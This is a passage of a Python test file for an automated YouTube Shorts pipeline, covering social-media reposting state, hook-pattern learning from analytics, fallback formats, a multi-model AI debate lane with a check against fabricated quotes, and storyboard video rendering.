            assert reels.main() == 0, name
    for name in ("load_notified", "save_notified", "catalog_entry"):
        with pytest.MonkeyPatch.context() as mp:
            mp.setattr(reels.notify, name, _raiser(name))
            assert reels.main() == 0, name


def test_reels_state_gets_the_both_halves_treatment():
    """The standing trap, now four times over: a tracked file the run writes must
    be in BOTH state_merge.FILES and the writing workflow's stash list."""
    root = Path(__file__).resolve().parents[1]
    pub = (root / ".github/workflows/publish.yml").read_text(encoding="utf-8")
    for rel in ("state/notified_ig.json", "state/notified_fb.json"):
        assert rel in sm.FILES, rel
        assert rel in pub, rel
        assert (root / rel).exists(), rel
        merged = json.loads(sm.merge_file(rel, json.dumps(["a", "b"]), json.dumps(["b", "c"])))
        assert sorted(merged) == ["a", "b", "c"]
        for junk in ("42", "null", '"str"', "{}"):
            assert sm.merge_file(rel, junk, json.dumps(["a"])) is not None
    # the Reel must be posted BEFORE the state-save, or the URL is never remembered
    assert pub.index("python -m factverse.reels") < pub.index("python -m factverse.state_merge")
    # and AFTER the pipeline, or there is no Short to post
    assert pub.index("factverse.ai_pipeline publish") < pub.index("python -m factverse.reels")
    for secret in _META_ENV:
        assert "secrets." + secret in pub, secret
    for name in ("config.json", "config.example.json"):
        text = (root / name).read_text(encoding="utf-8")
        assert '"instagram"' in text and '"facebook"' in text, name


# --------------------------------------------------------------- v3-D learning loop
import datetime as _dtd
from factverse import learn
from factverse import analytics as an
from factverse import gates as _gates

_TODAY = _dtd.date(2026, 9, 26)


def _vid(n: int) -> str:
    return f"vid{n:08d}"  # 11 chars, like a real YouTube id


def _ledger_row(n, fmt="news", hook="number", day="2026-09-01", status="PUBLISHED"):
    return {"status": status, "format": fmt, "hook_pattern": hook,
            "youtube_url": f"https://youtube.com/watch?v={_vid(n)}",
            "publish_at": f"{day}T16:45:00Z", "timestamp": f"{day}T12:30:00"}


def _write_state(tmp_path, rows, ledger, extra_lines=()):
    runs, ana = tmp_path / "runs.jsonl", tmp_path / "analytics.jsonl"
    runs.write_text("\n".join(json.dumps(r) for r in rows) + "\n", encoding="utf-8")
    snap = {"collected": "2026-09-25T18:57:55",
            "ledger_headers": ["video", "views", "estimatedMinutesWatched",
                               "averageViewDuration", "averageViewPercentage"],
            "ledger_videos": [[vid, views, 0, avd, 50.0] for vid, views, avd in ledger]}
    ana.write_text("\n".join([json.dumps(snap), *extra_lines]) + "\n", encoding="utf-8")
    return runs, ana


def _hook_state(tmp_path, per_hook: dict):
    """per_hook: pattern -> (n_videos, views_each, avd_each); all mature."""
    rows, ledger, n = [], [], 0
    for hook, (count, views, avd) in per_hook.items():
        for _ in range(count):
            n += 1
            rows.append(_ledger_row(n, hook=hook))
            ledger.append((_vid(n), views, avd))
    return _write_state(tmp_path, rows, ledger)


def test_ledger_query_args_filter_floor_and_cap():
    ids = [_vid(i) for i in range(250)]
    a = an.ledger_query_args(ids, _TODAY)
    assert a["filters"] == "video==" + ",".join(ids[-200:])
    assert a["startDate"] == "2026-08-24" and a["endDate"] == "2026-09-26"
    assert a["maxResults"] == 200 and a["dimensions"] == "video"
    assert "averageViewDuration" in a["metrics"].split(",")
    assert an.ledger_query_args([], _TODAY) is None


def test_ledger_ids_published_since_floor_once_each():
    early = _ledger_row(1, day="2026-08-20")                  # before the self-view cutoff
    rows = [early, _ledger_row(2, status="FACTCHECK_BLOCKED"),
            {"status": "PUBLISHED", "timestamp": "2026-09-02T10:00:00"},  # no url
            _ledger_row(3), _ledger_row(3), "junk", _ledger_row(4, day="2026-09-03")]
    assert learn.ledger_ids(rows) == [_vid(3), _vid(4)]


class _FakeYta:
    """Answers the two existing reports; the ledger query (the only one with
    `filters`) raises or answers depending on `fail`."""
    def __init__(self, fail):
        self.fail, self.calls = fail, []

    def reports(self):
        return self

    def query(self, **kw):
        self.calls.append(kw)
        if "filters" in kw and self.fail:
            raise RuntimeError("Invalid filter")
        if "filters" in kw:
            rows = [[_vid(1), 10, 1, 90, 40.0]]
            heads = ["video", "views", "estimatedMinutesWatched", "averageViewDuration",
                     "averageViewPercentage"]
        else:
            rows, heads = [["2026-09-01", 5]], ["day", "views"]
        answer = {"rows": rows, "columnHeaders": [{"name": h} for h in heads]}

        class _Q:
            def execute(self):
                return answer
        return _Q()


def test_collect_survives_a_failing_ledger_query(monkeypatch):
    monkeypatch.setattr(an.learn, "read_runs", lambda path=None: [_ledger_row(1)])
    snap = an.collect(_FakeYta(fail=True))
    assert snap["channel_days"] and snap["top_videos_7d"], "existing reports lost"
    assert "ledger_videos" not in snap
    ok = _FakeYta(fail=False)
    snap = an.collect(ok)
    assert snap["ledger_videos"] == [[_vid(1), 10, 1, 90, 40.0]]
    assert ok.calls[-1]["filters"] == "video==" + _vid(1)


def test_score_weights_api_seconds_and_waits_for_maturity(tmp_path):
    rows = [_ledger_row(1), _ledger_row(2), _ledger_row(3, day="2026-09-21")]  # #3 is 5 days old
    runs, ana = _write_state(tmp_path, rows, [(_vid(1), 30, 100), (_vid(2), 10, 20),
                                              (_vid(3), 500, 600)])
    s = learn.score(learn.read_runs(runs), learn.latest_metrics(ana), _TODAY)["hook:number"]
    assert s["videos"] == 3 and s["mature"] == 2 and s["views"] == 40
    assert s["wavd"] == (30 * 100 + 10 * 20) / 40   # 80 s; the immature 600 s is ignored
    assert s["share_target"] == 0.0 and not s["trusted"]


def test_trusted_needs_five_videos_and_a_hundred_views(tmp_path):
    for per_hook, want in (({"number": (4, 1000, 100)}, False),
                           ({"number": (5, 19, 100)}, False),     # 95 views
                           ({"number": (5, 20, 100)}, True)):     # 100 views
        runs, ana = _hook_state(tmp_path, per_hook)
        s = learn.score(learn.read_runs(runs), learn.latest_metrics(ana), _TODAY)
        assert s["hook:number"]["trusted"] is want, per_hook


def test_drop_rule_thresholds(tmp_path):
    def drops(per_hook):
        runs, ana = _hook_state(tmp_path, per_hook)
        return learn.dropped_patterns(
            learn.score(learn.read_runs(runs), learn.latest_metrics(ana), _TODAY))
    # one trusted arm: nothing to compare against
    assert drops({"number": (5, 20, 200), "quiet": (4, 20, 1)}) == []
    # exactly half is not below half
    assert drops({"number": (5, 20, 200), "quiet": (5, 20, 100)}) == []
    assert drops({"number": (5, 20, 200), "quiet": (5, 20, 99)}) == ["quiet"]
    # four losers: worst first, and never fewer than 3 active
    assert drops({"number": (5, 20, 200), "quiet": (5, 20, 10), "filter": (5, 20, 30),
                  "correction": (5, 20, 20), "consequence": (5, 20, 40)}) == ["quiet", "correction"]


def _old_pick(recent):
    # gates.pick_hook_pattern as it was before v3-D
    recent = set(recent[-4:])
    for p in _gates.HOOK_PATTERNS:
        if p not in recent:
            return p
    return _gates.HOOK_PATTERNS[0]


def test_pick_hook_pattern_unchanged_when_nothing_is_dropped():
    import itertools
    pats = _gates.HOOK_PATTERNS
    for k in range(0, 7):
        for recent in itertools.product(pats, repeat=min(k, 4)):
            recent = list(pats[:max(0, k - 4)]) + list(recent)
            assert _gates.pick_hook_pattern(recent) == _old_pick(recent), recent
            assert _gates.pick_hook_pattern(recent, pats) == _old_pick(recent), recent


def test_shrunk_rotation_still_rotates_and_never_picks_a_dropped_pattern():
    active = ("correction", "filter", "number")
    recent = ["quiet", "consequence"]
    for _ in range(12):
        p = _gates.pick_hook_pattern(recent, active)
        assert p in active and p not in recent[-2:], (p, recent)
        recent.append(p)
    assert set(recent[2:]) == set(active)


def test_bad_data_keeps_every_hook_pattern(tmp_path, monkeypatch):
    all5 = _gates.HOOK_PATTERNS
    assert learn.active_hook_patterns(tmp_path / "nope", tmp_path / "nope2", _TODAY) == all5
    runs, ana = _write_state(tmp_path, [_ledger_row(1), {"status": "PUBLISHED", "youtube_url": 7}],
                             [(_vid(1), "many", None)], extra_lines=("{not json", "[1,2]"))
    assert learn.active_hook_patterns(runs, ana, _TODAY) == all5
    ana.write_text('{"ledger_videos": [[1]], "ledger_headers": "video"}\n', encoding="utf-8")
    assert learn.active_hook_patterns(runs, ana, _TODAY) == all5

    # json.loads accepts Infinity; int(inf) raised and took the scoreboard with it
    runs, ana = _write_state(tmp_path, [_ledger_row(1)], [(_vid(1), float("inf"), float("nan"))])
    assert "Infinity" in ana.read_text(encoding="utf-8")
    assert "hook:number" in learn.scoreboard(runs, ana, _TODAY)

    def boom(*a, **k):
        raise RuntimeError("x")
    monkeypatch.setattr(learn, "score", boom)
    assert learn.active_hook_patterns(runs, ana, _TODAY) == all5


def test_news_lane_uses_the_learned_rotation(monkeypatch):
    seen = []
    monkeypatch.setattr(ap, "script_news", lambda c, **k: seen.append(k["hook_pattern"]) or None)
    monkeypatch.setattr(ap, "mark_failed", lambda t: None)
    monkeypatch.setattr(ap, "_recent_hook_patterns", lambda n=6: ["filter", "number"])
    monkeypatch.setattr(ap.learn, "active_hook_patterns", lambda: ("filter", "number", "quiet"))
    ap.build_script("news", _mixed_ranked())
    assert seen and set(seen) == {"quiet"}


def test_scoreboard_renders_arms_and_rotation(tmp_path):
    runs, ana = _hook_state(tmp_path, {"number": (5, 20, 130), "quiet": (2, 3, 10)})
    text = learn.scoreboard(runs, ana, _TODAY)
    assert "hook:number" in text and "format:news" in text and "2:10" in text
    assert "dropped: none" in text
    line = next(ln for ln in text.splitlines() if ln.startswith("hook:number"))
    assert line.split()[-2:] == ["100%", "yes"]


# --------------------------------------------------------------- v3-B.1 blocked-day fallback
def test_fallback_format_truth_table():
    """v3-B.1 decision 2: automatic runs try the tool lane first, a fallback may
    drop to evergreen once, an owner-forced run never falls back."""
    ff = ap._fallback_format
    # owner-forced (dispatch / CLI): the supervised-run contract, no fallback
    assert ff("tool", "tool", False, True) is None
    assert ff("news", "news", False, True) is None
    # automatic first run, a story format blocked
    assert ff("news", None, False, True) == "tool"
    assert ff("roundup", None, False, True) == "tool"
    assert ff("news", None, False, False) == "evergreen"      # flag off: as before
    # automatic first run where the utility lane itself chose tool
    assert ff("tool", None, False, True) == "evergreen"
    # evergreen never re-runs as evergreen
    assert ff("evergreen", None, False, True) is None
    assert ff("evergreen", "evergreen", True, True) is None
    # a fallback run blocked again: evergreen, one level only
    assert ff("tool", "tool", True, True) == "evergreen"
    assert ff("news", "tool", True, True) == "evergreen"


def test_blocked_runs_recurse_tool_then_evergreen(monkeypatch):
    calls = []
    monkeypatch.setattr(ap, "run", lambda **k: calls.append(k) or {"ok": True})
    monkeypatch.setattr(ap.fv, "flag", lambda name, default=False: name == "tool_format")
    assert ap._fall_back(True, "news", None, False) == {"ok": True}
    assert calls[-1] == {"publish": True, "force_format": "tool", "fallback": True, "attempt": 2}
    ap._fall_back(True, "tool", "tool", True, 2)
    assert calls[-1] == {"publish": True, "force_format": "evergreen", "fallback": True,
                         "attempt": 3}
    n = len(calls)
    # an owner-forced tool run that is blocked publishes nothing and recurses nowhere
    assert ap._fall_back(True, "tool", "tool", False) is None
    assert ap._fall_back(True, "evergreen", "evergreen", True) is None
    assert len(calls) == n


def test_every_gate_uses_the_fallback_helper():
    """The three gate sites used to hard-code evergreen; a fourth copy of that
    inline condition would silently bypass the tool-first rule."""
    src = (Path(__file__).resolve().parents[1] / "factverse" / "ai_pipeline.py").read_text(encoding="utf-8")
    # policy, advice, fact-check (v3-B.1) + the debate quote gate (v3-H #9)
    # + the evidence overclaim gate (v3-P.1)
    # + the opening contract (v3-P.2): pre-render lint, gate after the repair, refused repair
    # + the clone length floor (order 1225e): after the source repair, after the sentence check
    assert src.count("return _fall_back(publish, fmt, force_format, fallback, attempt)") == 10
    assert 'force_format="evergreen")' not in src


def test_fallback_chain_stops_at_three_attempts(monkeypatch):
    """v3-B.3: the 09-29 shape — tool blocked, then an evergreen request that fell
    through to news and was blocked, twice. Attempt 3 is the last; before the cap
    _fallback_format("news", "evergreen", True) re-ran it as evergreen forever."""
    calls = []
    monkeypatch.setattr(ap, "run", lambda **k: calls.append(k) or {"ok": True})
    monkeypatch.setattr(ap.fv, "flag", lambda name, default=False: name == "tool_format")
    assert ap.MAX_DAY_ATTEMPTS == 3
    ap._fall_back(True, "tool", None, False, 1)
    assert calls[-1]["force_format"] == "evergreen" and calls[-1]["attempt"] == 2
    ap._fall_back(True, "news", "evergreen", True, 2)
    assert calls[-1]["force_format"] == "evergreen" and calls[-1]["attempt"] == 3
    n = len(calls)
    assert ap._fall_back(True, "news", "evergreen", True, 3) is None
    assert len(calls) == n


# --------------------------------------------------------------- v3-H debate lane
from factverse import debate as dbt


def _dbt_transcript():
    seats = []
    for name, lab, st, r1, r2 in (
            ("Gemini 2.5 Flash", "Google", "YES",
             "Yes. Agents already draft code that juniors used to write, and the source shows teams hiring fewer of them.",
             "The cost argument ignores review time. FINAL: YES"),
            ("GPT-OSS 120B", "OpenAI", "NO",
             "No. Someone still has to review every change, and review is how juniors become seniors.",
             "Fewer hires is not zero hires. FINAL: NO"),
            ("Qwen 3.8", "Alibaba", "NO",
             "No. The source describes a slowdown in hiring, not a replacement of the role itself.",
             "")):
        seats.append({"name": name, "lab": lab, "short": name.split()[0], "provider": "x",
                      "model": "m", "served": "m", "r1": r1, "r2": r2, "stance": st,
                      "final": dbt.final_stance(r2, st)})
    return {"question": "Will AI agents replace junior developers?", "date": "2026-09-30",
            "story": {"title": "Teams hire fewer juniors", "url": "https://x.test/a", "source": "s"},
            "seats": seats}


def test_debate_panel_needs_keys_and_known_providers(monkeypatch):
    rows = [{"name": "Gemini 2.5 Flash", "lab": "Google", "provider": "gemini", "model": "gemini-2.5-flash"},
            {"name": "GPT-OSS 120B", "lab": "OpenAI", "provider": "groq", "model": "openai/gpt-oss-120b"},
            {"name": "Nemotron", "lab": "NVIDIA", "provider": "openrouter", "model": "n:free"},  # no key
            {"name": "Mystery", "lab": "X", "provider": "carrier-pigeon", "model": "m"},          # unknown
            "junk", {"name": "", "lab": "L", "provider": "groq", "model": "m"},                   # malformed
            {"name": "A", "lab": "L", "provider": "groq", "model": "a"},
            {"name": "B", "lab": "L", "provider": "groq", "model": "b"},
            {"name": "C", "lab": "L", "provider": "groq", "model": "c"}]
    monkeypatch.setattr(dbt.fv, "setting", lambda n, d=None: rows if n == "debate_panel" else d)
    monkeypatch.setattr(dbt.fv, "GEMINI_KEY", "g-key")
    monkeypatch.setenv("GROQ_API_KEY", "q-key")
    monkeypatch.delenv("OPENROUTER_API_KEY", raising=False)
    seats = dbt.panel()
    assert [s["name"] for s in seats] == ["Gemini 2.5 Flash", "GPT-OSS 120B", "A", "B", "C"]
    assert seats[1]["short"] == "GPT-OSS"
    monkeypatch.setattr(dbt.fv, "GEMINI_KEY", "")
    monkeypatch.delenv("GROQ_API_KEY")
    assert dbt.panel() == []                         # no keys, no seats — Wednesday runs normally


def test_debate_chat_bearer_only_and_fails_soft(monkeypatch, capsys):
    seen = {}

    class _R:
        def __init__(self, code, body):
            self.status_code, self._b = code, body

        def json(self):
            return self._b

    def fake_post(url, json=None, headers=None, timeout=None):
        seen.update(url=url, headers=headers, body=json)
        return _R(200, {"model": "openai/gpt-oss-120b-served",
                        "choices": [{"message": {"content": "<think>hidden plan</think> YES, **because** the source says so."}}]})
    monkeypatch.setenv("GROQ_API_KEY", "SECRET-KEY-123")
    monkeypatch.setattr(dbt.requests, "post", fake_post)
    seat = {"name": "GPT-OSS 120B", "lab": "OpenAI", "provider": "groq", "model": "openai/gpt-oss-120b"}
    txt, served = dbt._chat(seat, "Q?", 300)
    assert txt == "YES, because the source says so." and served == "openai/gpt-oss-120b-served"
    assert "SECRET-KEY-123" not in seen["url"]
    assert seen["headers"]["Authorization"] == "Bearer SECRET-KEY-123"
    monkeypatch.setattr(dbt.requests, "post", lambda *a, **k: _R(401, {"error": "bad key"}))
    assert dbt._chat(seat, "Q?", 300) == (None, "HTTP 401")

    def boom(*a, **k):
        raise dbt.requests.ConnectionError("Max retries exceeded with url: /v1?key=SECRET-KEY-123")
    monkeypatch.setattr(dbt.requests, "post", boom)
    txt, why = dbt._chat(seat, "Q?", 300)
    assert txt is None and why == "ConnectionError" and "SECRET" not in why
    assert "SECRET-KEY-123" not in capsys.readouterr().out
    monkeypatch.setattr(dbt.llm, "generate_exact", lambda p, m, **k: "No. Because.")
    g = {"name": "Gemini 2.5 Flash", "lab": "Google", "provider": "gemini", "model": "gemini-2.5-flash"}
    assert dbt._chat(g, "Q?", 300) == ("No. Because.", "gemini-2.5-flash")


def test_debate_stance_final_and_verbatim_trim():
    assert dbt.stance("Yes. Because") == "YES" and dbt.stance("  no — it") == "NO"
    assert dbt.stance("Maybe so") == "UNCLEAR"
    assert dbt.final_stance("fewer is not zero. FINAL: NO.", "YES") == "NO"
    assert dbt.final_stance("no marker", "YES") == "YES"
    long = ("Agents already write the boilerplate. Review still needs people. "
            "Teams are hiring fewer juniors this year according to the source")
    cut = dbt.trim_words(long, 12)
    assert cut == "Agents already write the boilerplate. Review still needs people."
    one = " ".join(f"w{i}" for i in range(40))
    c1 = dbt.trim_words(one, 10)
    assert c1.endswith("…") and one.startswith(c1[:-1])


def test_run_debate_needs_three_and_round_two_sees_the_others(monkeypatch):
    prompts = []

    def fake_chat(seat, prompt, max_tokens):
        prompts.append((seat["name"], prompt))
        if seat["name"] == "D":
            return None, "HTTP 404"
        if "YOUR FIRST ANSWER" in prompt:
            return "That misses the review cost. FINAL: NO", seat["model"]
        return ("Yes. " if seat["name"] == "A" else "No. ") + "Because the source says so.", seat["model"]
    monkeypatch.setattr(dbt, "_chat", fake_chat)
    seats = [{"name": n, "lab": "L", "provider": "groq", "model": n.lower(), "short": n} for n in "ABCD"]
    q = {"question": "Will it?", "grounding": "x" * 300, "title": "T", "url": "u", "source": "s"}
    t = dbt.run_debate(q, seats)
    assert [s["name"] for s in t["seats"]] == ["A", "B", "C"]
    assert t["seats"][0]["stance"] == "YES" and t["seats"][0]["final"] == "NO"
    r2 = [p for n, p in prompts if n == "A" and "YOUR FIRST ANSWER" in p][0]
    assert "- B (L):" in r2 and "- C (L):" in r2 and "- A (L):" not in r2
    assert dbt.run_debate(q, seats[2:]) is None      # 1 of 2 answer -> no debate today


def test_quote_gate_catches_words_no_model_said():
    t = _dbt_transcript()
    ok = {"debate": t, "scenes": [
        {"narration": 'Gemini put it bluntly: "Agents already draft code that juniors used to write".'},
        {"narration": 'GPT-OSS pushed back: “Someone still has to review every change”.'},
        {"narration": 'The question was simple: "Will AI agents replace junior developers?"'},
        {"narration": 'Qwen called it "a slowdown" and moved on.'}]}      # 2 words: not a quote claim
    assert dbt.fabricated_quotes(ok) == []
    bad = {"debate": t, "scenes": [
        {"narration": 'Qwen said "juniors are finished within two years" and meant it.'}]}
    assert dbt.fabricated_quotes(bad) == ["juniors are finished within two years"]
    assert dbt.fabricated_quotes({"scenes": bad["scenes"]}) == []          # not a debate script


def test_debate_transcript_is_popped_and_carried():
    raw = {"title": "T", "description": "d", "scenes": [{"narration": f"s{i}", "visual_query": "q"}
                                                         for i in range(6)],
           "debate": {"question": "planted", "seats": []}}
    s = ap._validate_script(raw, "T")
    assert "debate" not in s                        # a planted transcript never survives validation
    assert "debate" in ap._CARRY
    real = {"debate": _dbt_transcript()}
    assert ap._carry_over(real, s)["debate"]["question"].startswith("Will AI agents")


def test_decide_format_debate_day(monkeypatch):
    import datetime as dt
    wed, thu = dt.date(2026, 9, 30), dt.date(2026, 10, 1)
    flags = {"tool_format": True, "debate_format": True}
    monkeypatch.setattr(ap.fv, "flag", lambda name, default=False: flags.get(name, default))
    monkeypatch.setattr(ap, "viral_pick", lambda r: (r[0], 9.0, "a", "h"))
    monkeypatch.setattr(ap.debate, "panel", lambda: [{}] * 3)
    assert ap.decide_format(None, [_sig("tool")], today=wed)[0] == "debate"
    assert ap.decide_format(None, [_sig("tool")], today=thu)[0] == "tool"
    monkeypatch.setattr(ap.debate, "panel", lambda: [{}] * 2)
    assert ap.decide_format(None, [_sig("tool")], today=wed)[0] == "tool"       # 2 seats: no debate
    monkeypatch.setattr(ap.debate, "panel", lambda: [{}] * 3)
    monkeypatch.setattr(ap, "viral_pick", lambda r: (r[0], 10.0, "a", "h"))
    assert ap.decide_format(None, [_sig("tool")], today=wed)[0] == "news"       # a 10/10 story wins
    flags["debate_format"] = False
    monkeypatch.setattr(ap, "viral_pick", lambda r: None)
    assert ap.decide_format(None, [_sig("tool")], today=wed)[0] == "tool"
    assert ap.decide_format("debate", [])[0] == "debate"                        # forced is honoured


def test_build_script_debate_falls_back_to_the_utility_lane(monkeypatch):
    calls, orig = [], ap.build_script
    monkeypatch.setattr(ap, "build_script",
                        lambda fmt, r, v=None: calls.append(fmt) or (orig(fmt, r, v) if fmt == "debate" else "LANE"))
    monkeypatch.setattr(ap.debate, "pick_question", lambda c, f: None)
    monkeypatch.setattr(ap.fv, "flag", lambda name, default=False: name == "tool_format")
    assert ap.build_script("debate", []) == "LANE" and calls == ["debate", "tool"]
    monkeypatch.setattr(ap.fv, "flag", lambda name, default=False: False)
    calls.clear()
    assert ap.build_script("debate", []) == "LANE" and calls == ["debate", "evergreen"]


def test_debate_panel_block_is_idempotent():
    s = {"format": "debate", "title": "3 AIs Debated", "deliverable": None,
         "description": "Three AIs, one question.\n\nWhat each said.", "debate": _dbt_transcript()}
    ap.place_description_blocks(s)
    ap.place_description_blocks(s)
    assert s["description"].count(dbt.PANEL_MARK) == 1
    assert s["description"].index(dbt.PANEL_MARK) < s["description"].index("What each said")
    assert "GPT-OSS 120B (OpenAI)" in s["description"] and "not advice" in s["description"]


def test_debate_cards_render(tmp_path):
    from PIL import Image
    t = _dbt_transcript()
    t["seats"][2]["final"] = "UNCLEAR"
    t["seats"][0]["r1"] = " ".join(["verylongargument"] * 60)
    q = dbt.render_quote_card(t["seats"][0], t["date"], str(tmp_path / "q.png"))
    b = dbt.render_scoreboard(t, str(tmp_path / "b.png"))
    assert q and b
    assert Image.open(q).size == (1280, 720) and Image.open(b).size == (1280, 720)


def test_debate_wiring_secrets_config_and_keep_quotes():
    root = Path(__file__).resolve().parents[1]
    wf = (root / ".github/workflows/publish.yml").read_text(encoding="utf-8")
    for sec in ("GROQ_API_KEY", "OPENROUTER_API_KEY"):
        assert f"secrets.{sec}" in wf
    assert "tool | debate" in wf
    for name in ("config.json", "config.example.json"):
        cfg = json.loads((root / name).read_text(encoding="utf-8"))
        assert cfg["debate_format"] is True and len(cfg["debate_panel"]) == 5
        assert all(r["provider"] in dbt.PROVIDERS or r["provider"] == "gemini" for r in cfg["debate_panel"])
    src = (root / "factverse" / "ai_pipeline.py").read_text(encoding="utf-8")
    assert src.count("{_KEEP_QUOTES}") == 3 and "+ _KEEP_QUOTES +" in src   # 3 rewrite passes + advice


# --------------------------------------------------------------- v3-G.1 storyboard Shorts
from factverse import storyboard as sbd

_SBT_NARR = ("Your phone already does what ChatGPT does. Type I'll be there in five, and your "
             "keyboard suggests minutes. In one test the top suggestion was right 71 percent of the "
             "time, the second 12 percent. Small models run on your laptop, big models need a data center.")


def _sbt_words(text=_SBT_NARR, step=0.4):
    return [(round(i * step, 3), round(i * step + 0.35, 3), w) for i, w in enumerate(text.split())]


def _sbt_raw(extra=None):
    beats = [
        {"cue": "Your", "template": "statement",
         "slots": {"line": {"text": "Your phone already does this", "cue": "Your"}, "accent": "phone"}},
        {"cue": "Type", "template": "chat",
         "slots": {"user": {"text": "I'll be there in five", "cue": "Type"}, "ai": {"text": "minutes", "cue": "minutes"}}},
        {"cue": "In one", "template": "bars",
         "slots": {"bars": [{"label": {"text": "top suggestion", "cue": "top"}, "value": "71%"},
                            {"label": {"text": "second", "cue": "second"}, "value": "12%"}]}},
        {"cue": "Small models", "template": "compare",
         "slots": {"left": [{"text": "Small models", "cue": "Small"}, {"text": "run on your laptop", "cue": "laptop"}],
                   "right": [{"text": "Big models", "cue": "big"}, {"text": "need a data center", "cue": "data"}]}},
    ]
    return {"beats": beats + (extra or [])}


def _sbt_board(raw=None, domain=""):
    w = _sbt_words()
    return sbd.build_board(raw or _sbt_raw(), w, w[-1][1] + 0.5, domain), w


def test_storyboard_happy_path_keeps_every_beat_and_times_them():
    board, w = _sbt_board()
    assert [b["template"] for b in board["beats"]] == ["statement", "chat", "bars", "compare"]
    b0, b1 = board["beats"][0], board["beats"][1]
    assert b0["start"] == 0.0 and all(e["t"] < 0 for e in b0["els"])          # frame 1 fully drawn
    assert b1["start"] == w[7][0]                                            # the word "Type"
    ai = [e for e in b1["els"] if e["role"] == "ai"][0]
    assert ai["t"] == [x[0] for x in w if x[2].startswith("minutes")][0]     # revealed on its own word
    for a, b in zip(board["beats"], board["beats"][1:]):
        assert a["end"] == b["start"]


def test_storyboard_hostile_answers_never_raise():
    w = _sbt_words()
    for junk in (None, "beats", {"beats": "x"}, {"beats": [1, 2, 3]}, {"nope": []}):
        assert sbd.build_board(junk, w, 40.0) is None
    two = {"beats": _sbt_raw()["beats"][:2]}
    assert sbd.build_board(two, w, 40.0) is None                             # < 3 beats
    many = {"beats": _sbt_raw()["beats"][:1] + [
        {"cue": x[2], "template": "statement", "slots": {"line": {"text": "phone keyboard", "cue": x[2]}}}
        for x in w[1:40]]}
    board = sbd.build_board(many, w, 40.0)
    assert len(board["beats"]) == sbd.MAX_BEATS                              # 40 beats -> 8
    raw = _sbt_raw()
    raw["beats"][1] = {"cue": "Type", "template": "hologram", "slots": {}}   # unknown template
    raw["beats"][2]["slots"] = {"bars": "71%"}                              # wrong shape
    raw["beats"][3]["slots"]["left"][1]["text"] = "run on your laptop every single day"  # over 5 words
    board = sbd.build_board(raw, w, 40.0)
    assert [b["template"] for b in board["beats"]] == ["statement"] * 4
    assert board["beats"][1]["els"][0]["text"] == "Type I'll be there in five,"   # its first 6 narration words


def test_storyboard_gate_numbers_words_and_stop_words():
    narr = "the top suggestion was right 71 percent of the time"
    ok = [{"role": "bar", "text": "top suggestion", "value": "71%"}]
    assert sbd.gate_ok(ok, narr)
    assert not sbd.gate_ok([{"role": "bar", "text": "top suggestion", "value": "93%"}], narr)   # invented
    assert not sbd.gate_ok([{"role": "line", "text": "totally unrelated banana"}], narr)
    assert not sbd.gate_ok([{"role": "line", "text": "there that with"}], "there that with")   # stop-words only
    assert sbd.gate_ok([{"role": "chip", "text": "arxiv.org", "exempt": True},
                        {"role": "line", "text": "suggestion time"}], narr)
    # model text is data: markup survives as literal text and is judged like any text
    board, _ = _sbt_board()
    raw = _sbt_raw()
    raw["beats"][0]["slots"]["line"]["text"] = "<b>phone</b> keyboard"
    b0 = sbd.build_board(raw, _sbt_words(), 40.0)["beats"][0]
    assert b0["template"] == "statement" and b0["els"][0]["text"] == "<b>phone</b> keyboard"


def test_storyboard_timing_rules():
    w = _sbt_words()
    raw = _sbt_raw()
    # "ChatGPT" is spoken only BEFORE the chat beat's cue: a monotonic match cannot find it
    raw["beats"].insert(2, {"cue": "ChatGPT", "template": "statement",
                            "slots": {"line": {"text": "phone", "cue": "ChatGPT"}}})
    raw["beats"][1]["slots"]["ai"]["cue"] = "never said"                    # unmatched element cue
    board = sbd.build_board(raw, w, w[-1][1] + 0.5)
    assert [b["template"] for b in board["beats"]] == ["statement", "chat", "bars", "compare"]
    user, ai = board["beats"][1]["els"]
    assert ai["t"] == user["t"]                                               # appears with the previous element
    same = {"beats": raw["beats"][:2] + [{"cue": "In one", "template": "bars", "slots": {"bars": [
        {"label": {"text": "top suggestion", "cue": "top"}, "value": "71%"},
        {"label": {"text": "second suggestion", "cue": "top"}, "value": "12%"}]}}] + raw["beats"][4:]}
    bars = sbd.build_board(same, w, w[-1][1] + 0.5)["beats"][2]["els"]
    assert round(bars[1]["t"] - bars[0]["t"], 3) == sbd.STAGGER_S           # same word -> 120 ms stagger
    ev = sbd._events(board) + [board["length"]]
    assert max(b - a for a, b in zip(ev, ev[1:])) <= sbd.MAX_GAP_S          # the 2.5 s rule


def test_storyboard_beat_starts_on_its_first_element():
    """A beat whose first element is cued later used to leave an EMPTY stage."""
    w = _sbt_words()
    raw = _sbt_raw()
    raw["beats"][2]["cue"] = "In one"
    raw["beats"][2]["slots"]["bars"][0]["label"]["cue"] = "suggestion"     # later than "In one"
    board = sbd.build_board(raw, w, w[-1][1] + 0.5)
    bars = board["beats"][2]
    assert bars["start"] == min(e["t"] for e in bars["els"])
    assert board["beats"][1]["end"] == bars["start"]


def test_storyboard_frames_concat_and_encode_args():
    board, _ = _sbt_board()
    ts = sbd.frame_times(board)
    assert ts[0] == 0.0 and ts == sorted(set(ts)) and ts[-1] < board["length"]
    assert all(b["start"] in ts for b in board["beats"])
    txt = sbd.concat_list([(f"C:\\t\\{i}.png", t) for i, t in enumerate(ts)], board["length"])
    assert txt.startswith("ffconcat version 1.0") and "\\" not in txt
    durs = [float(l.split()[1]) for l in txt.splitlines() if l.startswith("duration")]
    assert abs(sum(durs) - board["length"]) < 0.01
    assert txt.strip().splitlines()[-1] == f"file 'C:/t/{len(ts) - 1}.png'"   # last frame listed twice
    a = sbd.encode_args("l.txt", "o.mp4")
    assert a[a.index("-crf") + 1] == "20" and a[a.index("-preset") + 1] == "medium"
    assert "fps=30,format=yuv420p" in a and "-an" in a


def test_storyboard_engine_index_and_label():
    import datetime as dt
    even = next(dt.date(2026, 10, d) for d in range(1, 9) if dt.date(2026, 10, d).timetuple().tm_yday % 2 == 0)
    assert sbd.engine_index(even) == 0 and sbd.engine_index(even + dt.timedelta(days=1)) == 1
    assert sbd.engine_of("C:\\out\\short_1_sb_20260930_1200.mp4") == "storyboard"
    assert sbd.engine_of("/tmp/out/short_2_20260930_1200.mp4") == "crop"


def _sbt_shorts_env(monkeypatch, tmp_path, flag=True):
    from factverse import shorts as sh
    monkeypatch.setattr(sh.eng, "dur", lambda v: 60.0)
    monkeypatch.setattr(sh.eng, "find_best_moments", lambda s: [{"scene_num": 1, "hook_text": "Your keyboard is an AI"}])
    monkeypatch.setattr(sh, "_ensure_font", lambda: tmp_path)
